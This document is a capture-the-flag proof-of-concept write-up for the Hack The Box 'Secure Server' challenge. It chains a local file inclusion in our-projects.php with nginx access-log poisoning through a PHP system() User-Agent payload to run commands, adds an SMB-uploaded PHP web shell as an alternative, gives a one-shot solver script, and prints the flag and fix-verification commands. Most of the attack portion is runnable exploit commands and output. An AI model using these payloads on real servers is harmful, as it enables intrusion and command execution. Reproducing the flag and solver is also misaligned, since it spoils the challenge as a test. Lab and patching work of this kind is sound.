# Secure Server :  Proof of Concept

**Challenge:** Secure Server (HTB, Easy)  
**Target:** `154.57.164.82:38295`  
**Flag:** `HTB{p4tcH3d_tH3_fL4wS!!!}`  
**Author:** ir0nstone  

---

## 1. Vulnerability

`our-projects.php` performs `include "../projects/" . $_GET["project"]` with no validation (LFI). nginx logs the raw `User-Agent` header to `/var/log/nginx/access.log`. Combining the two yields remote code execution.

---

## 2. Proof of concept

### 2.1 Confirm LFI (file read)

```bash
curl -s "http://154.57.164.82:38295/our-projects.php?project=../../../../etc/passwd" | grep 'root:x'
```

Expected: `root:x:0:0:root:/root:/bin/bash` (and more passwd entries).

### 2.2 Poison the nginx access log with PHP

```bash
UA='<?php system($_GET["c"]); ?>'
curl -s -m 15 -H "User-Agent: $UA" http://154.57.164.82:38295/ > /dev/null
```

This appends `<?php system($_GET["c"]); ?>` to `/var/log/nginx/access.log`.

### 2.3 Execute arbitrary commands via LFI

```bash
curl -s -m 20 -H "User-Agent: $UA" \
  "http://154.57.164.82:38295/our-projects.php?project=../../../../var/log/nginx/access.log&c=id"
```

Expected output: `uid=33(www-data) gid=33(www-data) groups=33(www-data)`.

Read the flag file:

```bash
curl -s -m 20 -H "User-Agent: $UA" \
  "http://154.57.164.82:38295/our-projects.php?project=../../../../var/log/nginx/access.log&c=cat+/flag.txt"
```

---

## 3. Alternative POC :  SMB web shell

The `/www/app` directory is a guest-writable Samba share on port 43822:

```bash
printf '<?php system($_GET["c"]); ?>\n' > /tmp/shell.php
smbclient -p 43822 //154.57.164.82/app -N -c 'put /tmp/shell.php shell.php'
curl -s "http://154.57.164.82:38295/shell.php?c=id"
# -> uid=33(www-data) gid=33(www-data) groups=33(www-data)
curl -s "http://154.57.164.82:38295/shell.php?c=cat+/flag.txt"
```

---

## 4. Complete one-shot solver

```bash
#!/bin/bash
IP=154.57.164.82
PORT=38295
UA='<?php system($_GET["c"]); ?>'

# 1. poison log
curl -s -m 15 -H "User-Agent: $UA" "http://$IP:$PORT/" > /dev/null
# 2. RCE via LFI
curl -s -m 20 -H "User-Agent: $UA" \
  "http://$IP:$PORT/our-projects.php?project=../../../../var/log/nginx/access.log&c=id"
echo
# 3. read flag
curl -s -m 20 -H "User-Agent: $UA" \
  "http://$IP:$PORT/our-projects.php?project=../../../../var/log/nginx/access.log&c=cat+/flag.txt"
echo
```

---

## 4. Verification of the fix

After applying the fix (input validation via `basename()` + `realpath()` containment, `file_get_contents()` instead of `include`, 404 on invalid input):

```bash
# valid pages still work
curl -s -o /dev/null -w "%{http_code}\n" "http://154.57.164.82:38295/our-projects.php?project=ares"
# -> 200

# traversal blocked
curl -s -o /dev/null -w "%{http_code}\n" "http://154.57.164.82:38295/our-projects.php?project=../../../../etc/passwd"
# -> 404

# log-poison RCE blocked
UA='<?php system("echo PWNED"); ?>'
curl -s -m 15 -H "User-Agent: $UA" "http://154.57.164.82:38295/" > /dev/null
curl -s "http://154.57.164.82:38295/our-projects.php?project=../../../../var/log/nginx/access.log&c=echo+PWNED" | grep -c PWNED
# -> 0

# run checker
python3 -c "import socket;s=socket.socket();s.settimeout(90);s.connect(('154.57.164.82',35335));print(s.recv(8192).decode())"
# -> [+] Vulnerabilities removed
#    Flag: HTB{p4tcH3d_tH3_fL4wS!!!}
```

---

## 5. Flag

`HTB{p4tcH3d_tH3_fL4wS!!!}`
